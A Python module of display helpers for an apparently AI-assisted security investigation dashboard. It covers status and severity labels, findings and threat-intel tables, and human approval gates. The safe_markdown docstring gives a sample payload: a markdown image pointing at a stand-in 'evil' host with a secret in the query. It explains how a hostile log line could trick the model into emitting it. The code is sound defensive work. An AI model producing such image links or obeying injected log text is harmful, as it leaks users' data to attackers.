"""Pure helpers that turn API data into things the UI shows. No Streamlit code, so they are testable.

Everything that came from logs or from the model is UNTRUSTED text. The UI shows it as plain text
or as sanitised markdown, never as HTML.
"""
import json
import re

STATUS_LABELS = {
    "pending": "⏳ Pending",
    "running": "⚙️ Running",
    "awaiting_approval": "🛑 Waiting for your approval",
    "completed": "✅ Completed",
    "rejected": "🚫 Rejected by analyst",
    "failed": "❌ Failed",
}
SEVERITY_LABELS = {
    "informational": "⚪ informational",
    "low": "🟢 low",
    "medium": "🟡 medium",
    "high": "🟠 high",
    "critical": "🔴 critical",
}
GATE_TITLES = {
    "threat_intel_lookup": "Approval 1: send indicators to ThreatFox (external service)",
    "final_report": "Approval 2: release the final report",
}
ACTIVE_STATUSES = {"pending", "running"}

_IMAGE_MD = re.compile(r"!\[[^\]]*\]\([^)]*\)")
_IMAGE_REF = re.compile(r"!\[[^\]]*\]\[[^\]]*\]")
_HTML_TAG = re.compile(r"<[^>]{1,200}>")


def status_label(status: str | None) -> str:
    return STATUS_LABELS.get(status or "", status or "unknown")


def severity_label(severity: str | None) -> str:
    return SEVERITY_LABELS.get(severity or "", severity or "not set")


def confidence_text(value) -> str:
    return f"{float(value):.0%}" if isinstance(value, (int, float)) else "n/a"


def safe_markdown(text: str | None) -> str:
    """Remove markdown images and HTML tags from untrusted text.

    A hostile log line could make the model write ![x](https://evil/?q=secret). Showing that would make
    the browser fetch the address on its own, which leaks data. Links stay, because a person must click them.
    """
    if not text:
        return ""
    text = _IMAGE_MD.sub("[image removed]", text)
    text = _IMAGE_REF.sub("[image removed]", text)
    return _HTML_TAG.sub("", text)


def pending_approval(detail: dict) -> dict | None:
    """The approval the analyst can act on now, or None. Only while the status says so."""
    if detail.get("status") != "awaiting_approval":
        return None
    pending = [a for a in detail.get("approvals", []) if a.get("decision") == "pending"]
    if not pending:
        return None
    return sorted(pending, key=lambda a: a.get("requested_at", ""))[-1]


def verification_index(result: dict) -> dict[str, str | None]:
    """finding id -> None if supported, otherwise the reason it was not."""
    check = (result or {}).get("verification") or {}
    index: dict[str, str | None] = {fid: None for fid in check.get("supported", [])}
    for item in check.get("unsupported", []):
        if isinstance(item, dict):
            index[item.get("id", "?")] = item.get("reason", "not supported")
    return index


def findings_rows(result: dict) -> list[dict]:
    result = result or {}
    verdicts = verification_index(result)
    rows = []
    for f in result.get("findings", []):
        fid = f.get("id", "?")
        if fid not in verdicts:
            verdict = "not checked"
        elif verdicts[fid] is None:
            verdict = "✅ evidence found"
        else:
            verdict = f"❌ {verdicts[fid]}"
        rows.append({
            "ID": fid,
            "Agent": f.get("agent", ""),
            "Claim": safe_markdown(f.get("claim", "")),
            "Evidence": ", ".join(f.get("evidence_ids", [])),
            "Confidence": confidence_text(f.get("confidence")),
            "Check": verdict,
        })
    return rows


def trace_rows(result: dict) -> list[dict]:
    return [
        {"Time": t.get("at", ""), "Agent": t.get("agent", ""), "What happened": safe_markdown(t.get("summary", ""))}
        for t in (result or {}).get("trace", [])
    ]


def timeline_rows(result: dict) -> list[dict]:
    return [
        {"Time": r.get("time") or "(no time)", "Line": r.get("line"), "Detection": r.get("detection_id", ""),
         "Event": r.get("text", "")}
        for r in (result or {}).get("timeline", [])
    ]


def attack_rows(result: dict) -> list[dict]:
    return [
        {"Finding": m.get("finding_id", ""), "Technique": m.get("technique_id", ""), "Name": m.get("name", ""),
         "Tactics": ", ".join(m.get("tactics", []) or []), "Confidence": confidence_text(m.get("confidence")),
         "Why (model-made)": safe_markdown(m.get("rationale", ""))}
        for m in (result or {}).get("attack_mappings", [])
    ]


def vulnerability_rows(result: dict) -> list[dict]:
    rows = []
    for v in (result or {}).get("vulnerabilities", []):
        score = v.get("cvss_score")
        rows.append({
            "CVE": v.get("cve_id", ""),
            "CVSS": f"{score} ({v.get('cvss_severity')})" if score is not None else "none",
            "Known exploited (CISA KEV)": "yes" if v.get("kev") else "no",
            "In the alert": "yes" if v.get("mentioned_in_alert") else "no",
            "Relevance (model-made)": v.get("relevance", ""),
            "Why": safe_markdown(v.get("rationale", "")),
            "NVD page": v.get("url", ""),
        })
    return rows


def threat_intel_rows(result: dict) -> list[dict]:
    rows = []
    for e in (result or {}).get("threat_intel", []):
        matches = e.get("matches", [])
        top = matches[0] if matches else {}
        rows.append({
            "Indicator": e.get("value", ""), "Type": e.get("type", ""), "Lookup": e.get("status", ""),
            "Matches": len(matches), "Malware": top.get("malware", ""),
            "Reporter confidence": f"{top['confidence_level']}%" if top.get("confidence_level") is not None else "",
            "Last seen": top.get("last_seen", "") or "",
        })
    return rows


def gate_summary(payload: dict | None) -> dict:
    """Split an approval payload into the parts the UI shows. Unknown or missing parts become empty."""
    payload = payload if isinstance(payload, dict) else {}
    return {
        "gate": payload.get("gate", "final_report"),
        "question": str(payload.get("question", "Approve?")),
        "destination": payload.get("destination"),
        "what_is_sent": payload.get("what_is_sent"),
        "indicators": [x for x in payload.get("indicators", []) if isinstance(x, dict)],
        "not_sent": [x for x in payload.get("not_sent", []) if isinstance(x, dict)],
        "severity": payload.get("severity"),
        "alert_type": payload.get("alert_type"),
        "confidence": payload.get("confidence"),
        "verified_findings": [x for x in payload.get("verified_findings", []) if isinstance(x, dict)],
        "unsupported_claims": [x for x in payload.get("unsupported_claims", []) if isinstance(x, dict)],
        "recommended_actions": [str(x) for x in payload.get("recommended_actions", [])],
        "report_preview": payload.get("report_preview", ""),
    }


def filter_investigations(rows: list[dict], query: str = "", statuses=None, severities=None) -> list[dict]:
    """Search by title (case-insensitive) and filter by status and severity. Empty filters mean 'all'."""
    query = (query or "").strip().lower()
    out = []
    for r in rows:
        if query and query not in str(r.get("title", "")).lower():
            continue
        if statuses and r.get("status") not in statuses:
            continue
        if severities and (r.get("severity") or "none") not in severities:
            continue
        out.append(r)
    return out


def evidence_bundle(detail: dict) -> str:
    """The whole investigation as JSON (alert, findings, evidence, trace, approvals, report) for the record."""
    keep = ["id", "title", "status", "severity", "confidence", "created_at", "updated_at", "request_text",
            "result", "report_markdown", "approvals", "error_message"]
    return json.dumps({k: detail.get(k) for k in keep}, indent=2, ensure_ascii=False, default=str)


def verification_rate(stats: dict) -> str:
    checked = stats.get("findings_checked", 0)
    if not checked:
        return "n/a"
    return f"{stats.get('findings_supported', 0) / checked:.0%}"


def approval_rows(stats: dict) -> list[dict]:
    rows = []
    for gate, counts in (stats.get("approvals") or {}).items():
        rows.append({"Gate": GATE_TITLES.get(gate, gate), "Approved": counts.get("approved", 0),
                     "Rejected": counts.get("rejected", 0), "Still pending": counts.get("pending", 0)})
    return rows
